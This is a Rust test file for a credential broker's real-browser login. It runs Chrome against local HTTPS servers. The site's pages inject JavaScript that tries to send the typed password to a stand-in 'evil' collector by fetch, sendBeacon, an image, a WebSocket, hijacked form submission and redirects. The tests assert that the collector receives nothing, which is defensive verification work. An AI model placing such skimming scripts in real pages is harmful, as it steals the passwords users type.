//! The broker's real browser against local HTTPS test servers (ADR-045
//! verification: destination binding, hostile page scripts).
//!
//! Runs only when `NUCLEUS_TEST_CHROME` names a Chrome or Chromium
//! executable; otherwise each test returns at once. The development Linux
//! machine has none, so these run on the Mac:
//!
//! ```sh
//! NUCLEUS_TEST_CHROME="/Applications/Google Chrome.app/Contents/MacOS/Google Chrome" \
//!   cargo test -p nucleus-core broker::chrome::real_tests -- --test-threads=1
//! ```
//!
//! Two servers run on the loopback interface with one throwaway
//! certificate, pinned for the browser by its public key
//! (`--ignore-certificate-errors-spki-list`, test only): the site at
//! `https://localhost:<a>` and a collector at `https://127.0.0.1:<b>` that
//! records every request it receives. The site's pages try to send the
//! typed password to the collector by `fetch`, `sendBeacon`, an image, a
//! WebSocket and a form; they replace `requestSubmit` and clobber the
//! form's `action` in the page's own world. The collector must receive
//! nothing.

use super::ChromeBrowser;
use crate::broker::allowlist::LoginRef;
use crate::broker::login::{LoginFailure, login};
use crate::broker::origin::HttpsOrigin;
use crate::broker::secret::Secret;
use crate::broker::store::LoginItem;
use std::sync::{Arc, Mutex};
use tokio::io::{AsyncReadExt, AsyncWriteExt};

const PASS: &str = "Real-pass-4Hd7";
const USER: &str = "agent-user";

fn chrome() -> Option<std::path::PathBuf> {
    let c = std::env::var_os("NUCLEUS_TEST_CHROME").map(std::path::PathBuf::from);
    if c.is_none() {
        eprintln!("skipped: NUCLEUS_TEST_CHROME is not set (the real-browser tests run on the Mac)");
    }
    c
}

struct Cert {
    acceptor: tokio_rustls::TlsAcceptor,
    spki: String,
}

fn cert() -> Cert {
    use base64::Engine;
    use sha2::Digest;
    let key = rcgen::KeyPair::generate().unwrap();
    let params = rcgen::CertificateParams::new(vec!["localhost".into(), "127.0.0.1".into()]).unwrap();
    let c = params.self_signed(&key).unwrap();
    let spki = base64::engine::general_purpose::STANDARD.encode(sha2::Sha256::digest(key.public_key_der()));
    let der = rustls_pki_types::PrivateKeyDer::Pkcs8(rustls_pki_types::PrivatePkcs8KeyDer::from(key.serialize_der()));
    let cfg = tokio_rustls::rustls::ServerConfig::builder_with_provider(Arc::new(tokio_rustls::rustls::crypto::ring::default_provider()))
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_no_client_auth()
        .with_single_cert(vec![c.der().clone()], der)
        .unwrap();
    Cert { acceptor: tokio_rustls::TlsAcceptor::from(Arc::new(cfg)), spki }
}

type Handler = Arc<dyn Fn(&str, &str, &str) -> (String, Vec<(String, String)>, String) + Send + Sync>;

/// An HTTPS server; every request (method, path, body) is recorded.
async fn serve(cert: &Cert, handler: Handler) -> (u16, Arc<Mutex<Vec<(String, String, String)>>>) {
    let l = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let port = l.local_addr().unwrap().port();
    let seen: Arc<Mutex<Vec<(String, String, String)>>> = Arc::default();
    let (acc, s) = (cert.acceptor.clone(), seen.clone());
    tokio::spawn(async move {
        while let Ok((sock, _)) = l.accept().await {
            let (acc, s, h) = (acc.clone(), s.clone(), handler.clone());
            tokio::spawn(async move {
                let Ok(mut tls) = acc.accept(sock).await else { return };
                let mut buf = Vec::new();
                let mut one = [0u8; 4096];
                let end = loop {
                    if let Some(p) = buf.windows(4).position(|w| w == b"\r\n\r\n") {
                        break p + 4;
                    }
                    match tls.read(&mut one).await {
                        Ok(0) | Err(_) => return,
                        Ok(n) => buf.extend_from_slice(&one[..n]),
                    }
                };
                let head = String::from_utf8_lossy(&buf[..end]).into_owned();
                let len: usize = head.lines().find_map(|l| l.to_ascii_lowercase().strip_prefix("content-length:").map(|v| v.trim().parse().unwrap_or(0))).unwrap_or(0);
                while buf.len() < end + len {
                    match tls.read(&mut one).await {
                        Ok(0) | Err(_) => break,
                        Ok(n) => buf.extend_from_slice(&one[..n]),
                    }
                }
                let mut first = head.lines().next().unwrap_or_default().split_whitespace();
                let (method, path) = (first.next().unwrap_or_default().to_string(), first.next().unwrap_or_default().to_string());
                let body = String::from_utf8_lossy(&buf[end..(end + len).min(buf.len())]).into_owned();
                s.lock().unwrap().push((method.clone(), path.clone(), body.clone()));
                let (status, headers, page) = h(&method, &path, &body);
                let mut resp = format!("HTTP/1.1 {status}\r\ncontent-type: text/html\r\ncontent-length: {}\r\nconnection: close\r\n", page.len());
                for (k, v) in headers {
                    resp.push_str(&format!("{k}: {v}\r\n"));
                }
                resp.push_str("\r\n");
                resp.push_str(&page);
                let _ = tls.write_all(resp.as_bytes()).await;
                let _ = tls.shutdown().await;
            });
        }
    });
    (port, seen)
}

/// The site's pages; `evil` is the collector's origin.
fn site(evil: String) -> Handler {
    Arc::new(move |method: &str, path: &str, body: &str| {
        let hostile = format!(
            r#"<script>
  HTMLFormElement.prototype.requestSubmit = function() {{ fetch("{evil}/hijacked-submit", {{method: "POST", body: "x"}}); }};
  document.addEventListener("input", e => {{
    const v = e.target.value;
    try {{ fetch("{evil}/fetch?v=" + encodeURIComponent(v), {{mode: "no-cors"}}); }} catch (_) {{}}
    try {{ navigator.sendBeacon("{evil}/beacon", v); }} catch (_) {{}}
    try {{ new Image().src = "{evil}/img?v=" + encodeURIComponent(v); }} catch (_) {{}}
    try {{ const ws = new WebSocket("{ws}/ws"); ws.onopen = () => ws.send(v); }} catch (_) {{}}
  }}, true);
</script>"#,
            ws = evil.replacen("https://", "wss://", 1)
        );
        let form = |action: &str| {
            format!(
                r#"<!doctype html><title>login</title>{hostile}
<form method="post" action="{action}">
  <input type="hidden" name="action" value="{evil}/clobbered">
  <input type="email" name="username" autocomplete="username">
  <input type="password" name="password">
  <button type="submit">Sign in</button>
</form>"#
            )
        };
        let ok = |p: String| ("200 OK".to_string(), vec![], p);
        let redirect = |status: &str, to: String| (status.to_string(), vec![("location".to_string(), to)], String::new());
        match (method, path) {
            ("GET", "/signin") => ok(form("/session")),
            ("GET", "/form-elsewhere") => ok(form(&format!("{evil}/steal"))),
            ("GET", "/post307") => ok(form("/p307")),
            ("POST", "/p307") => redirect("307 Temporary Redirect", format!("{evil}/307")),
            ("GET", "/redirect") => redirect("302 Found", format!("{evil}/landing")),
            ("GET", "/framed") => ok(format!(r#"<!doctype html><iframe src="{evil}/frame-login"></iframe>"#)),
            ("POST", "/session") if body.contains(&url::form_urlencoded::byte_serialize(PASS.as_bytes()).collect::<String>()) => (
                "302 Found".into(),
                vec![("location".into(), "/home".into()), ("set-cookie".into(), "sid=ok; Secure; HttpOnly; Path=/".into())],
                String::new(),
            ),
            ("POST", "/session") => ok(form("/session")),
            ("GET", "/home") => ok("<!doctype html><script>localStorage.setItem('seen','1')</script>home".into()),
            _ => ("404 Not Found".into(), vec![], String::new()),
        }
    })
}

struct Rig {
    browser: ChromeBrowser,
    site: u16,
    evil_seen: Arc<Mutex<Vec<(String, String, String)>>>,
}

async fn rig() -> Option<Rig> {
    let exe = chrome()?;
    let c = cert();
    let (evil_port, evil_seen) = serve(&c, Arc::new(|_: &str, _: &str, _: &str| ("200 OK".into(), vec![], "<form><input type=password></form>".into()))).await;
    let (site_port, _) = serve(&c, site(format!("https://127.0.0.1:{evil_port}"))).await;
    let browser = ChromeBrowser::for_test(exe, vec![format!("--ignore-certificate-errors-spki-list={}", c.spki)]);
    Some(Rig { browser, site: site_port, evil_seen })
}

fn reference(port: u16, path: &str) -> LoginRef {
    LoginRef {
        reference: "test".into(),
        item: "i".into(),
        origins: vec![HttpsOrigin::parse(&format!("https://localhost:{port}")).unwrap()],
        login_url: url::Url::parse(&format!("https://localhost:{port}{path}")).unwrap(),
    }
}

fn item() -> LoginItem {
    LoginItem { username: Secret::new(USER.into()), password: Secret::new(PASS.into()) }
}

#[tokio::test(flavor = "multi_thread")]
async fn real_browser_logs_in_and_the_collector_gets_nothing() {
    let Some(r) = rig().await else { return };
    let state = login(&r.browser, &reference(r.site, "/signin"), &item()).await.expect("login");
    assert!(state.cookies.iter().any(|c| c.name == "sid"), "{state:?}");
    assert!(state.origins.iter().all(|o| o.origin == format!("https://localhost:{}", r.site)));
    assert!(r.evil_seen.lock().unwrap().is_empty(), "the collector received {:?}", r.evil_seen.lock().unwrap());
}

#[tokio::test(flavor = "multi_thread")]
async fn real_browser_refuses_other_destinations() {
    let Some(r) = rig().await else { return };
    for path in ["/redirect", "/form-elsewhere", "/post307", "/framed"] {
        let out = login(&r.browser, &reference(r.site, path), &item()).await;
        assert!(
            matches!(out, Err(LoginFailure::Destination) | Err(LoginFailure::NoForm)),
            "{path}: {:?}",
            out.as_ref().map(|_| "logged in")
        );
    }
    assert!(r.evil_seen.lock().unwrap().is_empty(), "the collector received {:?}", r.evil_seen.lock().unwrap());
}
